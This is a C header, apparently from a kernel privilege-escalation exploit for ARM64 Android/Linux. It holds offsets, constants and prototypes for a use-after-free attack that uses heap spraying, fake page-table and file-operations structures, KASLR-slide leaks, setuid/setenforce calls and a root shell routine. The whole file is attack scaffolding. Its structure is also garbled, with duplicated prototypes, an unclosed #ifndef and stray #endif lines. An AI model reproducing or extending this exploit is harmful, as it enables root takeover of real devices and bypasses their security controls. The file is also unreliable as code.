/* SPDX-License-Identifier: AGPL-3.0-only */
#ifndef COMMON_H
#define COMMON_H

#define _GNU_SOURCE
#define __ARM 1

#include "offset.h"

#define PAGE_SHIFT 12
#define PAGE_SIZE (1UL << PAGE_SHIFT)
#define KS_PAGE_SIZE 4096
#define KS_PAGE_MASK 0xfffULL

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/memfd.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "kernelsnitch/utils.h"

#define SKB_DATA_DELTA (-0xEC0LL)   /* 4.14: SKB_MAX_HEAD(0)=0x1000-SKB_DATA_ALIGN(shinfo=0x140)=0xEC0 */


#define MM_STRUCT_SZ 0x370       /* sizeof(struct mm_struct)（kmem_cache_create 参数） */
#define MM_ORDER 3
#define CORE 0
#define KSNITCH_COLLISIONS 6   /* 需要 5 个碰撞（4 约束，min-of-5 复测后假阳性 ~2e-4） */

#define ORDER3_SIZE (PAGE_SIZE << MM_ORDER)
#define PIPE_CANDIDATE_PAGES 8
#define SKB_SEND_SIZE (ORDER3_SIZE * 2)
#define FOPS_TABLE_OFF FOPS_OFF
#define SKB_FRAG_BIAS 0

#define FAKE_TASK_PRIO 120
#define FAKE_WAITER_PRIO 130

#define TASK_COMM_LEN 16
#define SELINUX_KERNEL_SID 1

#define KMALLOC_SHIFT_HIGH (PAGE_SHIFT + 1)
#define KMALLOC_BUCKETS (KMALLOC_SHIFT_HIGH + 1)
#define KMALLOC_CGROUP_TYPE 2
#define KMALLOC_PIPE_INDEX 11
#define KMALLOC_CACHE_SLOT(type, index) \
  (KMALLOC_CACHES + ((type) * KMALLOC_BUCKETS + (index)) * 8)
#define KMALLOC_CGROUP_PIPE_SLOT \
  KMALLOC_CACHE_SLOT(KMALLOC_CGROUP_TYPE, KMALLOC_PIPE_INDEX)


#define PIPE_MIN_PARTIAL 5
#define PIPE_CPU_PARTIAL 2
#define PIPE_PARTIAL_GROUPS \
  ((PIPE_MIN_PARTIAL + PIPE_CPU_PARTIAL - 1) / PIPE_CPU_PARTIAL)

#define P0_KERNEL_PHYS_DELTA (P0_KERNEL_PHYS_LOAD - P0_PHYS_OFFSET)
#define P0_DATA_ALIAS_CONST(image_addr) \
  (P0_PAGE_OFFSET | ((image_addr) - KIMAGE_TEXT_BASE + P0_KERNEL_PHYS_DELTA))

#define CONSUMER_CORE (CORE + 1)
#define PSELECT_ROUTE_NFDS 320
#define PSELECT_ENTER_DELAY_USEC 50000
#define PSELECT_TIMEOUT_SEC 5
#ifndef ROUTE_WAIT_SECONDS
#define ROUTE_WAIT_SECONDS 8
int oneflow_run(void);
int duoflow_run(void);
int rootsh_run(void);
int fopsboot_run(void);
int fopsboot2_run(void);
int rootloop_run(void);
ssize_t read_timeout_ms(int fd, void *buf, size_t n, int ms);
uintptr_t spawn_dual_write_agent_and_leak(int *out_s1, int *out_s2,
                                          uintptr_t va1, size_t n1,
                                          uintptr_t va2, size_t n2,
                                          pid_t *out_pid);
int stage2_exec_run(uintptr_t slide);
void spray_release(void);
void spray_disable(void);

#endif
#define SLIDE_NFULNL_LOGGER \
  P0_DATA_ALIAS_CONST(SLIDE_NFULNL_LOGGER_IMAGE)
#define SLIDE_LOGGERS_0_1 P0_DATA_ALIAS_CONST(SLIDE_LOGGERS_0_1_IMAGE)
#define SLIDE_RANDOM_BOOT_ID_DATA \
  P0_DATA_ALIAS_CONST(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE)
#define SLIDE_INIT_TASK P0_DATA_ALIAS_CONST(SLIDE_INIT_TASK_IMAGE)
#define SLIDE_ROOT_TASK_GROUP \
  P0_DATA_ALIAS_CONST(SLIDE_ROOT_TASK_GROUP_IMAGE)
#define SLIDE_SYSCTL_BOOTID P0_DATA_ALIAS_CONST(SLIDE_SYSCTL_BOOTID_IMAGE)

/* 验证/攻击用的 mm_struct 字段与 fake-PGD 布局（PD2156 实测） */
#define MM_PGD_OFF 0x48ULL           /* check_and_switch_context: ldr x8,[mm,#0x48] */
#define PGD_PAGE_KERNEL_OFF 0x5000ULL
#define PGD_PAYLOAD_OFF (PGD_PAGE_KERNEL_OFF - SKB_DATA_DELTA)
#define PGD_BLOCK_FLAGS 0x751ULL            /* valid|block|AF(0x400)|AP=01(0x40,EL0+EL1)|SH=inner(0x300)|AttrIndx=4(0x10,NORMAL) */
extern uintptr_t agent_phys_target;
int perf_slide_run(uintptr_t *out_slide);
extern int slide_write_done;

#define PAGE_PAYLOAD_FOPS 0
#define PAGE_PAYLOAD_SLIDE_FOPS 2  /* SLIDE 链布局 + fake fops 表 + fake PGD 表 */
#define PAGE_PAYLOAD_SLIDE 1

struct kernelsnitch_shared_state;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};





extern uintptr_t page_base;
extern uintptr_t fake_lock;
extern uintptr_t fake_w0;
extern uintptr_t fake_task;
extern uintptr_t fake_parent;
extern uintptr_t fake_right;
extern uintptr_t fake_left;
extern uintptr_t fake_fops;
extern uintptr_t fops_table_slide;
extern uintptr_t binwrite_target;

extern char ashmem_path[256];
extern int setgid_ret;
extern int setuid_ret;
extern int setenforce_ret;
extern int setenforce_errno;
extern uint64_t pipe_page_slab_cache[PIPE_CANDIDATE_PAGES];
extern uint32_t pipe_page_type[PIPE_CANDIDATE_PAGES];
extern char physrw_readback[64];
extern char physrw_after_write[64];
extern int kaslr_done;
extern int kaslr_step;
extern uint64_t kaslr_base;
extern uint64_t kaslr_slide;
extern char found_task_comm[TASK_COMM_LEN + 1];
extern int root_ready_pipe[2];


/* ksonly 诊断模式：只运行 KernelSnitch，不触发 UAF */
extern uintptr_t last_leaked_mm;
void log_meminfo(const char *tag);
extern int slide_write_active;
extern int slide_route_delay_usec;
extern uintptr_t slide_write_target;
extern uintptr_t slide_write_value;
extern uintptr_t slide_write_task;
extern int ctrl_no_send;
uint64_t slide_write_test_run(void);
extern int g_probe_skip_lock_self;
void read_first_line(const char *path, char *buf, size_t len);
void log_startup_context(void);
void disable_rseq_for_thread(void);
long futex_op(
    uint32_t *uaddr, int op, uint32_t val,
    const struct timespec *timeout, uint32_t *uaddr2, uint32_t val3);
long sched_setattr_tid(int tid, int nice_value);
uintptr_t p0_data_alias(uintptr_t image_addr);
uintptr_t data_addr(uintptr_t image_addr);
uintptr_t kaslr_image_addr(uintptr_t image_addr);
uintptr_t text_addr(uintptr_t image_addr);
void put64(unsigned char *p, size_t off, uint64_t value);
void put32(unsigned char *p, size_t off, uint32_t value);
void put_fake_fops_table(unsigned char *p, size_t off);
pid_t clone_child(void);
int open_memfd(pid_t child);
int prepare_skb_payload(uintptr_t base, int payload_mode);
uintptr_t prepare_controlled_page(int payload_mode);

void fdset_put_word(fd_set *set, int word, uint64_t value);

int slide_pselect_words_per_set(void);
int slide_pselect_global_word(int waiter_word);
int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value);
void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name);
void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex);
void open_slide_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd);
void slide_pselect_stack_copy(void);
int hex_value(char c);
uint64_t slide_read_stext(void);
uint64_t slide_child_leak_stext(void);




int oneflow_run(void);
int duoflow_run(void);
int rootsh_run(void);
int fopsboot_run(void);
int fopsboot2_run(void);
int rootloop_run(void);
ssize_t read_timeout_ms(int fd, void *buf, size_t n, int ms);
uintptr_t spawn_dual_write_agent_and_leak(int *out_s1, int *out_s2,
                                          uintptr_t va1, size_t n1,
                                          uintptr_t va2, size_t n2,
                                          pid_t *out_pid);
int stage2_exec_run(uintptr_t slide);
void spray_release(void);
void spray_disable(void);

#endif
